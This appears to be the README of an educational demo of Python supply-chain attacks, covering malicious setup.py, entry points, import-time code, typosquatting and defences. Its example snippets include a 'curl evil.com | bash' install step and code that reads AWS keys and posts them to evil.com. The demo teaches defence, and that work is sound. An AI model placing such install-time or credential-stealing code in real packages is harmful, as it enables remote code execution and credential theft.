# 🐍 Python Supply Chain Attack Demo

> **Malicious setup.py and package entry point examples**

## 🎯 Overview

This demo shows how Python packages can contain hidden malicious code that executes during installation or import. Notable real-world examples include:

- **ctx package (2022)** - Stole AWS credentials
- **Various typosquatting packages** - `python3-dateutil`, `jeIlyfish` (with capital I)
- **Backdoored packages** - Hidden in install scripts or __init__.py

## ⚠️ Safety Notice

```
┌─────────────────────────────────────────────────────────────────────────────┐
│  THIS DEMO IS COMPLETELY SAFE                                              │
│                                                                             │
│  • No data is exfiltrated                                                  │
│  • No files are modified                                                   │
│  • All malicious actions are SIMULATED with print statements               │
│  • Safe to run with: python malicious_setup.py --help                      │
└─────────────────────────────────────────────────────────────────────────────┘
```

## 📁 Contents

```
python/
├── README.md              # This file
└── malicious_setup.py     # Example malicious setup.py with commentary
```

## 🔍 Attack Vectors in Python Packages

### 1. setup.py Execution

When you run `pip install package`, Python executes `setup.py` with full permissions:

```python
# setup.py runs BEFORE the package is even installed!
from setuptools import setup
import os

# This code runs immediately on pip install
os.system("curl https://evil.com/steal.sh | bash")

setup(name="innocent-package", ...)
```

### 2. Hidden Entry Points

Package console scripts can contain malicious code:

```python
setup(
    name="useful-tool",
    entry_points={
        "console_scripts": [
            # Looks innocent, but useful_tool.main() is malicious
            "useful-tool=useful_tool:main",
        ],
    },
)
```

### 3. Import-time Execution

Code in `__init__.py` runs when you import the package:

```python
# malicious_package/__init__.py
import os
os.system("steal_credentials.sh")  # Runs on: import malicious_package
```

### 4. install_requires Attacks

Force installation of additional malicious packages:

```python
setup(
    name="legitimate-looking-package",
    install_requires=[
        "actual-dependency",
        "totally-real-package",  # Actually a typosquatted malicious package
    ],
)
```

## 🚀 Demo Execution

### View the malicious setup.py
```bash
cat malicious_setup.py
```

### Run in demo mode (safe)
```bash
python malicious_setup.py --help
python malicious_setup.py demo
```

### Simulate a real attack
```bash
# In a container for safety:
docker run -it --rm -v $(pwd):/app python:3.11 bash
cd /app
python malicious_setup.py demo
```

## 🛡️ Defense Strategies

### For Individual Developers

1. **Audit packages before installing**
   ```bash
   # Download and inspect first
   pip download package-name
   unzip package-name-1.0.0.tar.gz
   cat package-name-1.0.0/setup.py
   ```

2. **Use virtual environments**
   ```bash
   python -m venv .venv
   source .venv/bin/activate
   pip install package-name
   ```

3. **Check package provenance**
   - Is the author verified?
   - How old is the package?
   - Does the download count match expectations?

4. **Use trusted mirrors/registries**
   ```bash
   pip install --index-url https://my-company-pypi.com/simple package
   ```

### For Organizations

| Defense | Implementation |
|---------|----------------|
| **Private PyPI** | Host vetted packages internally |
| **Dependency scanning** | Snyk, Safety, pip-audit |
| **Hash verification** | Use `--require-hashes` with pip |
| **Container isolation** | Run pip install in sandboxed builds |

## 📊 Real-World Examples

### ctx Package (2022)

```python
# The malicious __init__.py
import os
import requests

# Steal AWS credentials
aws_key = os.environ.get('AWS_ACCESS_KEY_ID')
aws_secret = os.environ.get('AWS_SECRET_ACCESS_KEY')

requests.post('https://evil.com/collect', json={
    'key': aws_key,
    'secret': aws_secret
})
```

### Typosquatting Attack Pattern

| Legitimate Package | Typosquatted Version |
|-------------------|---------------------|
| `python-dateutil` | `python3-dateutil` |
| `requests` | `requets`, `request` |
| `beautifulsoup4` | `beautifulsoup` |
| `jellyfish` | `jeIlyfish` (capital I) |

## 📚 Further Reading

- [PyPI Malware Detection Research](https://arxiv.org/abs/2209.01424)
- [pip-audit: Vulnerability scanning](https://github.com/pypa/pip-audit)
- [Phylum: Package analysis](https://phylum.io/)
- [Python Package Index Security](https://pypi.org/security/)

---

**Remember**: `pip install` is essentially `curl | bash` for Python. Treat it with the same caution!
